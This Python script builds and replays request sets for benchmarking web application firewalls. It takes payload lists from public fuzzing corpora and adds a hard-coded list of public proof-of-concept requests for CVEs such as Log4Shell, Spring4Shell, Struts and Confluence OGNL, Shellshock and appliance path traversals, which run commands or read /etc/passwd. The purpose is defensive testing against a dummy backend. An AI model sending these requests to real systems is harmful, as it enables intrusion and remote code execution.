"""Request sets for the WAF efficacy scenarios beyond the CRS corpus, and a
sender that replays one through a proxy (docs/benchmarks/evaluation.md: E9, E10):

  E9   third-party data: attack payloads from PayloadsAllTheThings and
       SecLists (MIT), each placed in a query argument, a form field, a JSON
       member and a header (XXE in an XML body), and the CSIC 2010 HTTP
       dataset (benign and anomalous requests to a shop application);
  E16  HttpParamsDataset (MIT): labelled normal and anomalous parameter
       values, each as a query argument;
  E10  public proof-of-concept requests of high-impact web CVEs (Log4Shell
       and its obfuscations, Spring4Shell, Struts, Confluence OGNL, path
       traversal appliances, ...) with benign look-alikes. Request shapes
       only, sent to the rig's dummy backend.

  attackset.py fetch <dir>                    the pinned files, checked
  attackset.py build payloads <dir> <out> [--per-class N] [--seed S]
  attackset.py build csic <dir> <out> [--sample N] [--seed S]
  attackset.py build cve <out>
  attackset.py build httpparams <dir> <out>
  attackset.py send <set> <ip:port> <out> [--conc N] [--host H] [--new-conn]
  attackset.py summarize <set> <results> <engine>   (JSON lines on stdout)

A set is JSON lines: id, set, class, position, label (attack | benign),
method, path, headers ([name, value]...), body (latin-1 text), and cve for
E10. The sender writes exactly those bytes over TLS and records the status
(0 with an error when there is none). Each of its --conc workers keeps its
connection while the server does (a new one for every request with
--new-conn); a request that finds a kept connection closed, with nothing
answered, is sent again on a new one.
"""

import concurrent.futures
import hashlib
import json
import pathlib
import random
import socket
import ssl
import sys
import threading
import urllib.parse
import urllib.request

PATT = "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/22a2a5f0a3016efd5ecf83d77512d5db2d01ce0a"
SECLISTS = "https://raw.githubusercontent.com/danielmiessler/SecLists/9d4bac77227046b9dfb13f9caa4e5f0f96377e09"
CSIC = ("https://raw.githubusercontent.com/msudol/Web-Application-Attack-Datasets/"
        "424c6e1c1951570473d9d6c0227eaaac6fdd6d02/OriginalDataSets/csic_2010")

# file: (url, sha256, class)
FILES = {
    "patt-sqli-union.txt": (f"{PATT}/SQL%20Injection/Intruder/Generic_UnionSelect.txt", "97c0c29b5a7dd86522968f697aa945c99279a46bcfdc23abc91380b5843ddf10", "sqli"),
    "patt-sqli-error.txt": (f"{PATT}/SQL%20Injection/Intruder/Generic_ErrorBased.txt", "0db851ce365ffa9042b0609f692abc5e06e39c1af175503f12a9ae58e2459b32", "sqli"),
    "patt-sqli-time.txt": (f"{PATT}/SQL%20Injection/Intruder/Generic_TimeBased.txt", "5151d74486f125e2cea74c5a4883036680892f36df2bd9aaa40fa42ecacda810", "sqli"),
    "patt-sqli-auth.txt": (f"{PATT}/SQL%20Injection/Intruder/Auth_Bypass.txt", "37c699933b6985816b53235d21efbcd89a6c3fa7538abab913bc6796ca481d9e", "sqli"),
    "patt-sqli-polyglots.txt": (f"{PATT}/SQL%20Injection/Intruder/SQLi_Polyglots.txt", "06891d333220a7094ff6623a3d03224738c672fc3977b6d4a9f8de91c77c4bdf", "sqli"),
    "sl-sqli-generic.txt": (f"{SECLISTS}/Fuzzing/Databases/SQLi/Generic-SQLi.txt", "09e5930609e4ce0663505168432796881f493ec0e63643300166d36ed57d40ec", "sqli"),
    "sl-sqli-quick.txt": (f"{SECLISTS}/Fuzzing/Databases/SQLi/quick-SQLi.txt", "99301faba9413833c02cf9d74a5a32a06482aea5b373f8e843edbca3ca2b0b7e", "sqli"),
    "patt-xss-jhaddix.txt": (f"{PATT}/XSS%20Injection/Intruders/JHADDIX_XSS.txt", "8465814a841462c2996e43c04df12419b428a9fa1205dc809feac6d5748bbad6", "xss"),
    "patt-xss-rsnake.txt": (f"{PATT}/XSS%20Injection/Intruders/RSNAKE_XSS.txt", "af3a62d97a170c4847343a653dd3bf0b5bd98671154327fde521fddff7818606", "xss"),
    "patt-xss-portswigger.txt": (f"{PATT}/XSS%20Injection/Intruders/port_swigger_xss_cheatsheet_event_handlers.txt", "bf7ea694b7be2d88e96bcddf04ce7735023e075c2387c43429cb1c3e028148c4", "xss"),
    "patt-xss-polyglots.txt": (f"{PATT}/XSS%20Injection/Intruders/XSS_Polyglots.txt", "9f6c3b5e327827b24bd30f7786fd4e0834a13ea5d3ebceee401e0d63f4e754eb", "xss"),
    "sl-xss-polyglots.txt": (f"{SECLISTS}/Fuzzing/XSS/Polyglots/XSS-Polyglots.txt", "6c834cacfcbf17699d91d383a3af500116237d17df83b4c3498caaec5832eafb", "xss"),
    "patt-lfi-jhaddix.txt": (f"{PATT}/File%20Inclusion/Intruders/JHADDIX_LFI.txt", "72f8385f3660da85e65d9bae538f435830a9710b5edd1947b0388d3524085a6f", "lfi"),
    "patt-traversal.txt": (f"{PATT}/Directory%20Traversal/Intruder/directory_traversal.txt", "9e97863bdb5ded069a1df215888aaa4feb2d000e067d2eefaafd1b37586fb204", "lfi"),
    "sl-lfi-jhaddix.txt": (f"{SECLISTS}/Fuzzing/LFI/LFI-Jhaddix.txt", "2fe4a8e45cb25ced4cd21344744c7821acdf050ce07bf3299d7ef3529cacf1a3", "lfi"),
    "patt-rce.txt": (f"{PATT}/Command%20Injection/Intruder/command_exec.txt", "e67a624f363af20b3c35b0016445454a7a36cfe85f9e4ce996b91755e602cf33", "rce"),
    "patt-rce-unix.txt": (f"{PATT}/Command%20Injection/Intruder/command-execution-unix.txt", "93d437305481bcf88f2adb742cba0de8c447a0e62377b9acb481e82c887aa5d4", "rce"),
    "sl-unix-attacks.txt": (f"{SECLISTS}/Fuzzing/UnixAttacks.fuzzdb.txt", "ad8f82b076aecb15094cdac8ec94aeaba5f52d742425154fdbf8a3d4361e259e", "rce"),
    "patt-ssti.txt": (f"{PATT}/Server%20Side%20Template%20Injection/Intruder/ssti.fuzz", "c79d8cf64202da8333e50d7ae14ade1100e13f25676323846372b189fbb7d138", "ssti"),
    "patt-xxe.txt": (f"{PATT}/XXE%20Injection/Intruders/XXE_Fuzzing.txt", "6fa2260a5405f62eb2b20038b041f4d292283ca423cbbe7fdb2c18644ba17769", "xxe"),
    "patt-xxe-attacks.txt": (f"{PATT}/XXE%20Injection/Intruders/xml-attacks.txt", "9c05eddabe7ec82bb7f3f73ac7079c900e86b80031b6963c1cd3017f58ca9a17", "xxe"),
    "patt-nosql.txt": (f"{PATT}/NoSQL%20Injection/Intruder/NoSQL.txt", "ba5994a56478bf3bbb8622c60f8a8ee0d79173e575346d1e1010c1e8f00f5431", "nosql"),
    "patt-ldap.txt": (f"{PATT}/LDAP%20Injection/Intruder/LDAP_FUZZ.txt", "57e33640bebbe7ea1a3468fc9e04439aeb8402fc3549ea83fc92a382fa8382cc", "ldap"),
    "csic-normal-test.txt": (f"{CSIC}/normalTrafficTest.txt", "f05dfc312d5d14fd1ed8371de27a9e4deab3dc09265f5d7f9df2643df8385089", None),
    "csic-anomalous-test.txt": (f"{CSIC}/anomalousTrafficTest.txt", "12fa4f0d496ceb859bb2652abf7f0f0ed8c59e1d9ce501b8a9a0ef38a625c046", None),
    # E16: HttpParamsDataset (MIT): 19,304 normal and 11,763 anomalous
    # parameter values (SQL injection, XSS, path traversal, command injection)
    "httpparams-full.csv": ("https://raw.githubusercontent.com/Morzeux/HttpParamsDataset/926670a710283f87c05b554680facf3f9530548c/payload_full.csv",
                            "a4e62ba13435ad3dd583c5790db2175629020fc41c56e1b26baa02a9ae45f03d", None),
}

UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36"
BASE = [["User-Agent", UA], ["Accept", "*/*"], ["Accept-Language", "en-US,en;q=0.9"]]


def fetch(directory):
    d = pathlib.Path(directory)
    d.mkdir(parents=True, exist_ok=True)
    for name, (url, sha, _) in FILES.items():
        f = d / name
        if not f.exists():
            with urllib.request.urlopen(url, timeout=60) as r:
                f.write_bytes(r.read())
        got = hashlib.sha256(f.read_bytes()).hexdigest()
        if got != sha:
            sys.exit(f"checksum mismatch: {name}")
    print(f"{len(FILES)} files checked in {d}")


def payload_lines(path):
    out = []
    for raw in pathlib.Path(path).read_bytes().splitlines():
        line = raw.decode("utf-8", "replace").strip("\r")
        if line.strip() and not line.startswith("#"):
            out.append(line)
    return out


def header_safe(value):
    return all(32 <= ord(c) < 127 for c in value)


def place(payload, cls, position):
    """The request carrying `payload` at `position` (None: not placeable)."""
    if position == "xml":
        body = payload if payload.lstrip().startswith("<") else f"<root><q>{payload}</q></root>"
        return "POST", "/api/import", [["Content-Type", "application/xml"]], body
    if position == "query":
        return "GET", "/search?q=" + urllib.parse.quote(payload, safe=""), [], ""
    if position == "form":
        return ("POST", "/submit", [["Content-Type", "application/x-www-form-urlencoded"]],
                "q=" + urllib.parse.quote_plus(payload))
    if position == "json":
        return "POST", "/api/items", [["Content-Type", "application/json"]], json.dumps({"q": payload})
    if position == "header":
        if not header_safe(payload):
            return None
        return "GET", "/", [["Referer", "https://bench.test/?q=" + payload]], ""
    raise ValueError(position)


def build_payloads(directory, out, per_class, seed):
    d = pathlib.Path(directory)
    by_class = {}
    for name, (_, _, cls) in FILES.items():
        if cls:
            by_class.setdefault(cls, []).extend(payload_lines(d / name))
    rng = random.Random(seed)
    n = 0
    with open(out, "w") as f:
        for cls in sorted(by_class):
            unique = sorted(set(by_class[cls]))
            rng.shuffle(unique)
            chosen = unique[:per_class]
            positions = ["xml"] if cls == "xxe" else ["query", "form", "json", "header"]
            for i, payload in enumerate(chosen):
                for pos in positions:
                    placed = place(payload, cls, pos)
                    if placed is None:
                        continue
                    method, path, headers, body = placed
                    f.write(json.dumps({"id": f"pl-{cls}-{i}-{pos}", "set": "payloads", "class": cls,
                                        "position": pos, "label": "attack", "method": method, "path": path,
                                        "headers": BASE + headers, "body": body}) + "\n")
                    n += 1
    print(f"{n} requests ({', '.join(f'{c}: {min(len(set(v)), per_class)}' for c, v in sorted(by_class.items()))} payloads)")


def csic_requests(path, label):
    text = pathlib.Path(path).read_bytes().decode("latin-1").replace("\r\n", "\n")
    blocks, current = [], []
    for line in text.split("\n"):
        if line.startswith(("GET ", "POST ", "PUT ")) and current:
            blocks.append(current)
            current = []
        current.append(line)
    if current:
        blocks.append(current)
    out = []
    for block in blocks:
        method, target, _ = block[0].split(" ", 2)
        url = urllib.parse.urlsplit(target)
        path = url.path + ("?" + url.query if url.query else "")
        headers, body, i = [], "", 1
        while i < len(block) and block[i].strip():
            name, _, value = block[i].partition(":")
            if name.lower() not in ("host", "connection", "content-length"):
                headers.append([name.strip(), value.strip()])
            i += 1
        body = "\n".join(l for l in block[i + 1:] if l.strip())
        out.append((method, path, headers, body, label))
    return out


def build_csic(directory, out, sample, seed):
    d = pathlib.Path(directory)
    rng = random.Random(seed)
    n = 0
    with open(out, "w") as f:
        for name, label in (("csic-normal-test.txt", "benign"), ("csic-anomalous-test.txt", "attack")):
            reqs = csic_requests(d / name, label)
            rng.shuffle(reqs)
            for i, (method, path, headers, body, label) in enumerate(reqs[:sample]):
                f.write(json.dumps({"id": f"csic-{label}-{i}", "set": "csic", "class": "csic",
                                    "position": "request", "label": label, "method": method, "path": path,
                                    "headers": headers, "body": body}) + "\n")
                n += 1
    print(f"{n} requests")


def build_httpparams(directory, out):
    """Every HttpParamsDataset value as the `q` query argument (E16)."""
    import csv
    rows = list(csv.DictReader(open(pathlib.Path(directory) / "httpparams-full.csv", encoding="utf-8", errors="replace")))
    with open(out, "w") as f:
        for i, r in enumerate(rows):
            label = "benign" if r["label"] == "norm" else "attack"
            f.write(json.dumps({"id": f"hp-{i}", "set": "httpparams", "class": r["attack_type"],
                                "position": "query", "label": label, "method": "GET",
                                "path": "/search?q=" + urllib.parse.quote(r["payload"], safe=""),
                                "headers": BASE, "body": ""}) + "\n")
    print(f"{len(rows)} requests")


# Public proof-of-concept request shapes (as in vendor and CERT advisories and
# public scanners' templates), aimed at the rig's dummy backend. "drs" names
# the Azure DRS rule of the same CVE where there is one
# (scripts/waf/azure-coverage.py).
JNDI = "ldap://oob.bench.invalid/a"
CVES = [
    # Log4Shell CVE-2021-44228 and its common obfuscations, in headers, query and JSON
    ("CVE-2021-44228", "log4shell-ua", "GET", "/", [["User-Agent", "${jndi:%s}" % JNDI]], "", "800100"),
    ("CVE-2021-44228", "log4shell-xapi", "GET", "/", [["X-Api-Version", "${jndi:%s}" % JNDI]], "", "800100"),
    ("CVE-2021-44228", "log4shell-query", "GET", "/?q=" + urllib.parse.quote("${jndi:%s}" % JNDI), [], "", "800100"),
    ("CVE-2021-44228", "log4shell-json", "POST", "/api/login", [["Content-Type", "application/json"]], json.dumps({"user": "${jndi:%s}" % JNDI}), "800100"),
    ("CVE-2021-44228", "log4shell-lower", "GET", "/", [["X-Forwarded-For", "${${lower:j}ndi:${lower:l}dap://oob.bench.invalid/a}"]], "", "800100"),
    ("CVE-2021-44228", "log4shell-empty-default", "GET", "/", [["User-Agent", "${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://oob.bench.invalid/a}"]], "", "800100"),
    ("CVE-2021-44228", "log4shell-env", "GET", "/", [["Referer", "${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap${env:NaN:-:}//oob.bench.invalid/a}"]], "", "800100"),
    ("CVE-2021-44228", "log4shell-dns", "GET", "/", [["Authorization", "Bearer ${jndi:dns://oob.bench.invalid/a}"]], "", "800100"),
    ("CVE-2021-44228", "log4shell-urlenc-cookie", "GET", "/", [["Cookie", "session=" + urllib.parse.quote("${jndi:rmi://oob.bench.invalid/a}")]], "", "800100"),
    ("CVE-2021-44228", "log4shell-date", "GET", "/", [["User-Agent", "${${date:'j'}${date:'n'}${date:'d'}${date:'i'}:ldap://oob.bench.invalid/a}"]], "", "800100"),
    # Spring4Shell CVE-2022-22965: class loader properties bound from a form
    ("CVE-2022-22965", "spring4shell", "POST", "/app/greeting", [["Content-Type", "application/x-www-form-urlencoded"],
        ["suffix", "%>//"], ["c1", "Runtime"], ["c2", "<%"], ["DNT", "1"]],
        "class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di%20if(%22j%22.equals(request.getParameter(%22pwd%22)))%7B%7D%25%7Bsuffix%7Di"
        "&class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp"
        "&class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT"
        "&class.module.classLoader.resources.context.parent.pipeline.first.prefix=tomcatwar"
        "&class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat=", "800110"),
    ("CVE-2022-22965", "spring4shell-query", "GET", "/app/greeting?class.module.classLoader.URLs%5B0%5D=0", [], "", "800112"),
    # Spring Cloud Function CVE-2022-22963: SpEL in a routing header
    ("CVE-2022-22963", "spring-cloud-function", "POST", "/functionRouter", [["spring.cloud.function.routing-expression",
        'T(java.lang.Runtime).getRuntime().exec("touch /tmp/pwned")'], ["Content-Type", "text/plain"]], "test", "800111"),
    # Spring Cloud Gateway CVE-2022-22947: SpEL in an actuator route
    ("CVE-2022-22947", "spring-cloud-gateway", "POST", "/actuator/gateway/routes/hacktest", [["Content-Type", "application/json"]],
        json.dumps({"id": "hacktest", "filters": [{"name": "AddResponseHeader", "args": {"name": "Result",
            "value": "#{new String(T(org.springframework.util.StreamUtils).copyToByteArray(T(java.lang.Runtime).getRuntime().exec(new String[]{\"id\"}).getInputStream()))}"}}],
            "uri": "http://example.com"}), "800113"),
    # Text4Shell CVE-2022-42889: Commons Text interpolation
    ("CVE-2022-42889", "text4shell-script", "GET", "/search?q=" + urllib.parse.quote("${script:javascript:java.lang.Runtime.getRuntime().exec('touch /tmp/pwned')}"), [], "", ""),
    ("CVE-2022-42889", "text4shell-url", "GET", "/search?q=" + urllib.parse.quote("${url:UTF-8:http://oob.bench.invalid/}"), [], "", ""),
    ("CVE-2022-42889", "text4shell-dns", "POST", "/submit", [["Content-Type", "application/x-www-form-urlencoded"]],
        "q=" + urllib.parse.quote_plus("${dns:address|oob.bench.invalid}"), ""),
    # Confluence OGNL CVE-2022-26134 (in the URI) and CVE-2023-22527 (template parameter)
    ("CVE-2022-26134", "confluence-ognl-uri", "GET", "/%24%7B%40java.lang.Runtime%40getRuntime%28%29.exec%28%22id%22%29%7D/", [], "", ""),
    ("CVE-2023-22527", "confluence-template", "POST", "/template/aui/text-inline.vm", [["Content-Type", "application/x-www-form-urlencoded"]],
        "label=%5Cu0027%2B%23request%5Cu005b%5Cu0027.KEY_velocity.struts2.context%5Cu0027%5Cu005d.internalGet(%5Cu0027ognl%5Cu0027)"
        ".findValue(%23parameters.x,%7B%7D)%2B%5Cu0027&x=%40org.apache.struts2.ServletActionContext%40getResponse()"
        ".setHeader(%27X-Cmd%27,(new%20freemarker.template.utility.Execute()).exec(%7B%27id%27%7D))", ""),
    # Apache Struts CVE-2017-5638 (OGNL in Content-Type) and CVE-2023-50164 (upload path traversal)
    ("CVE-2017-5638", "struts-content-type", "GET", "/struts2-showcase/index.action", [["Content-Type",
        "%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):"
        "((#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance("
        "@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil."
        "getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#cmd='id').(#ros=(@org.apache.struts2."
        "ServletActionContext@getResponse().getOutputStream())).(#ros.flush())}"]], "", "99001009"),
    ("CVE-2023-50164", "struts-upload", "POST", "/upload.action", [["Content-Type", "multipart/form-data; boundary=----b"]],
        "------b\r\nContent-Disposition: form-data; name=\"Upload\"; filename=\"shell.jsp\"\r\nContent-Type: text/plain\r\n\r\n"
        "<% out.println(\"x\"); %>\r\n------b\r\nContent-Disposition: form-data; name=\"uploadFileName\"\r\n\r\n"
        "../../../../../tmp/shell.jsp\r\n------b--\r\n", "800114"),
    # Appliance path traversal and RCE CVEs Azure DRS lists (MS-ThreatIntel-CVEs)
    ("CVE-2020-5902", "f5-tmui", "GET", "/tmui/login.jsp/..;/tmui/locallb/workspace/fileRead.jsp?fileName=/etc/passwd", [], "", "99001001"),
    ("CVE-2019-19781", "citrix-traversal", "GET", "/vpn/../vpns/cfg/smb.conf", [], "", "99001002"),
    ("CVE-2019-11510", "pulse-traversal", "GET", "/dana-na/../dana/html5acc/guacamole/../../../../../../etc/passwd?/dana/html5acc/guacamole/", [], "", "99001006"),
    ("CVE-2018-13379", "fortinet-traversal", "GET", "/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession", [], "", "99001008"),
    ("CVE-2020-14882", "weblogic-console", "GET", "/console/css/%252e%252e%252fconsole.portal", [], "", "99001011"),
    ("CVE-2021-41773", "apache-traversal", "GET", "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd", [], "", ""),
    ("CVE-2021-34473", "proxyshell", "GET", "/autodiscover/autodiscover.json?@evil.invalid/mapi/nspi/?&Email=autodiscover/autodiscover.json%3F@evil.invalid", [], "", ""),
    ("CVE-2014-6271", "shellshock", "GET", "/cgi-bin/status", [["User-Agent", "() { :; }; /bin/bash -c 'id'"]], "", ""),
    ("CVE-2017-9841", "phpunit-eval", "POST", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", [["Content-Type", "text/plain"]], "<?php system('id'); ?>", ""),
    ("CVE-2018-7600", "drupalgeddon2", "POST", "/user/register?element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax",
        [["Content-Type", "application/x-www-form-urlencoded"]], "form_id=user_register_form&_drupal_ajax=1&mail[#post_render][]=passthru&mail[#type]=markup&mail[#markup]=id", ""),
    ("CVE-2019-3396", "confluence-widget", "POST", "/rest/tinymce/1/macro/preview", [["Content-Type", "application/json"]],
        json.dumps({"contentId": "1", "macro": {"name": "widget", "body": "", "params": {"url": "https://www.viddler.com/v/23464dc5", "_template": "file:///etc/passwd"}}}), "99001003"),
    ("CVE-2022-1388", "f5-icontrol", "POST", "/mgmt/tm/util/bash", [["Content-Type", "application/json"], ["Connection", "keep-alive, X-F5-Auth-Token"],
        ["X-F5-Auth-Token", "a"], ["Authorization", "Basic YWRtaW46"]], json.dumps({"command": "run", "utilCmdArgs": "-c id"}), ""),
    ("CVE-2021-26084", "confluence-ognl-2021", "POST", "/pages/createpage-entervariables.action", [["Content-Type", "application/x-www-form-urlencoded"]],
        "queryString=%5cu0027%2b%7bClass.forName%28%5cu0027javax.script.ScriptEngineManager%5cu0027%29.newInstance%28%29%7d%2b%5cu0027", ""),
    ("CVE-2023-46604", "activemq-openwire-http", "POST", "/admin/send.jsp", [["Content-Type", "application/x-www-form-urlencoded"]],
        "JMSDestination=x&JMSText=" + urllib.parse.quote_plus("<bean class=\"java.lang.ProcessBuilder\" init-method=\"start\"><constructor-arg><list><value>id</value></list></constructor-arg></bean>"), ""),
]
# Benign requests that look like the above (false-positive checks)
CVE_BENIGN = [
    ("benign", "dollar-brace-text", "POST", "/api/notes", [["Content-Type", "application/json"]], json.dumps({"note": "Set ${HOME} and ${PATH} in your shell profile."}), ""),
    ("benign", "class-field", "POST", "/api/schedule", [["Content-Type", "application/json"]], json.dumps({"class": "math", "module": "algebra", "teacher": "Ms. Kim"}), ""),
    ("benign", "spring-docs-query", "GET", "/search?q=" + urllib.parse.quote("spring cloud function routing expression example"), [], "", ""),
    ("benign", "template-text", "POST", "/submit", [["Content-Type", "application/x-www-form-urlencoded"]], "q=" + urllib.parse.quote_plus("Hello {{name}}, your order #123 ships today."), ""),
    ("benign", "jndi-word", "GET", "/search?q=" + urllib.parse.quote("what is jndi in java"), [], "", ""),
    ("benign", "path-with-dots", "GET", "/docs/v1.2.3/release-notes.html", [], "", ""),
]


def build_cve(out):
    with open(out, "w") as f:
        for label, rows in (("attack", CVES), ("benign", CVE_BENIGN)):
            for cve, name, method, path, headers, body, drs in rows:
                f.write(json.dumps({"id": f"cve-{name}", "set": "cve", "class": cve if label == "attack" else "benign",
                                    "position": name, "label": label, "cve": cve, "drs_rule": drs,
                                    "method": method, "path": path, "headers": BASE + headers, "body": body}) + "\n")
    print(f"{len(CVES)} PoC requests ({len({c[0] for c in CVES})} CVEs), {len(CVE_BENIGN)} benign look-alikes")


class Closed(Exception):
    """The connection ended before any byte of a response."""


def read_response(sock, method):
    """The final response's status and whether the connection can be used
    again (its whole body read, no "Connection: close", nothing after it)."""
    buf = b""

    def more():
        nonlocal buf
        chunk = sock.recv(65536)
        if not chunk:
            raise EOFError
        buf += chunk

    def line():
        nonlocal buf
        while b"\r\n" not in buf:
            if len(buf) > 65536:
                raise ValueError("line too long")
            more()
        out, buf = buf.split(b"\r\n", 1)
        return out

    def skip(n):
        nonlocal buf
        while n > len(buf):
            n -= len(buf)
            buf = b""
            more()
        buf = buf[n:]

    status = 0
    try:
        while True:
            try:
                parts = line().decode("latin-1").split(" ")
            except (EOFError, ConnectionError):
                if not buf and status == 0:
                    raise Closed from None
                raise
            if len(parts) < 2 or not parts[1].isdigit():
                raise ValueError("no status line")
            status = int(parts[1])
            headers = {}
            while True:
                h = line()
                if not h:
                    break
                name, _, value = h.partition(b":")
                headers[name.strip().lower()] = value.strip().lower()
            if not 100 <= status < 200 or status == 101:
                break
        keep = parts[0] == "HTTP/1.1" and b"close" not in headers.get(b"connection", b"")
        if method == "HEAD" or status in (204, 304):
            pass
        elif b"chunked" in headers.get(b"transfer-encoding", b""):
            while True:
                size = int(line().split(b";")[0], 16)
                if size == 0:
                    while line():
                        pass
                    break
                skip(size)
                line()
        elif b"content-length" in headers:
            skip(int(headers[b"content-length"]))
        else:
            keep = False
        return status, keep and not buf
    except (EOFError, OSError, ValueError):
        if status:  # the status is what the set asks; the connection is spent
            return status, False
        raise


class Sender:
    def __init__(self, target, host, reuse=True, timeout=10):
        ip, port = target.rsplit(":", 1)
        self.addr, self.host, self.reuse, self.timeout = (ip, int(port)), host, reuse, timeout
        self.ctx = ssl.create_default_context()
        self.ctx.check_hostname = False
        self.ctx.verify_mode = ssl.CERT_NONE
        self.local = threading.local()

    def connect(self):
        raw = socket.create_connection(self.addr, timeout=self.timeout)
        try:
            return self.ctx.wrap_socket(raw, server_hostname=self.host)
        except Exception:
            raw.close()
            raise

    def drop(self):
        sock = getattr(self.local, "sock", None)
        self.local.sock = None
        if sock is not None:
            sock.close()

    def exchange(self, data, method):
        sock = getattr(self.local, "sock", None)
        kept = sock is not None
        if not kept:
            sock = self.local.sock = self.connect()
        try:
            try:
                sock.sendall(data)
            except OSError as sent:
                # Answered before the whole request was read, perhaps: read it.
                try:
                    status, _ = read_response(sock, method)
                except (Closed, EOFError, OSError, ValueError):
                    raise sent from None
                self.drop()
                return status
            status, keep = read_response(sock, method)
        except (Closed, ConnectionError, ssl.SSLEOFError) as e:
            self.drop()
            if kept:
                return self.exchange(data, method)
            raise e
        except Exception:
            self.drop()
            raise
        if not (keep and self.reuse):
            self.drop()
        return status

    def send(self, req):
        body = req["body"].encode("utf-8", "surrogateescape") if req["body"] else b""
        lines = [f"{req['method']} {req['path']} HTTP/1.1", f"Host: {self.host}"]
        names = set()
        for name, value in req["headers"]:
            if name.lower() in ("host", "content-length"):
                continue
            names.add(name.lower())
            lines.append(f"{name}: {value}")
        if body or req["method"] in ("POST", "PUT"):
            lines.append(f"Content-Length: {len(body)}")
        if not self.reuse and "connection" not in names:
            lines.append("Connection: close")
        head = ("\r\n".join(lines) + "\r\n\r\n").encode("latin-1", "replace")
        try:
            return {"id": req["id"], "status": self.exchange(head + body, req["method"])}
        except Exception as e:
            return {"id": req["id"], "status": 0, "error": type(e).__name__}


def send(set_path, target, out, conc, host, reuse):
    reqs = [json.loads(l) for l in open(set_path)]
    sender = Sender(target, host, reuse)
    with concurrent.futures.ThreadPoolExecutor(conc) as pool, open(out, "w") as f:
        for r in pool.map(sender.send, reqs):
            f.write(json.dumps(r) + "\n")


def summarize(set_path, results_path, engine):
    meta = {json.loads(l)["id"]: json.loads(l) for l in open(set_path)}
    groups = {}
    for line in open(results_path):
        r = json.loads(line)
        m = meta[r["id"]]
        key = (m["set"], m["class"], m["position"] if m["set"] != "cve" else "-", m["label"])
        g = groups.setdefault(key, {"n": 0, "blocked": 0, "refused": 0, "passed": 0, "errors": 0, "missed": []})
        g["n"] += 1
        s = r["status"]
        if s == 403:
            g["blocked"] += 1
        elif s == 0:
            g["errors"] += 1
        elif s in (400, 405, 411, 413, 414, 431, 501, 505):
            g["refused"] += 1
        else:
            g["passed"] += 1
            if m["label"] == "attack" and m["set"] == "cve":
                g["missed"].append(m["position"])
    for (set_, cls, pos, label), g in sorted(groups.items()):
        print(json.dumps({"kind": "dataset", "set": set_, "engine": engine, "class": cls, "position": pos,
                          "label": label, **g}))


def main():
    a = sys.argv[1:]
    opt = lambda name, default: type(default)(a[a.index(name) + 1]) if name in a else default
    if a[:1] == ["fetch"]:
        fetch(a[1])
    elif a[:2] == ["build", "payloads"]:
        build_payloads(a[2], a[3], opt("--per-class", 300), opt("--seed", 7))
    elif a[:2] == ["build", "csic"]:
        build_csic(a[2], a[3], opt("--sample", 3000), opt("--seed", 7))
    elif a[:2] == ["build", "cve"]:
        build_cve(a[2])
    elif a[:2] == ["build", "httpparams"]:
        build_httpparams(a[2], a[3])
    elif a[:1] == ["send"]:
        send(a[1], a[2], a[3], opt("--conc", 32), opt("--host", "bench.test"), "--new-conn" not in a)
    elif a[:1] == ["summarize"]:
        summarize(a[1], a[2], a[3])
    else:
        sys.exit(__doc__)


main()
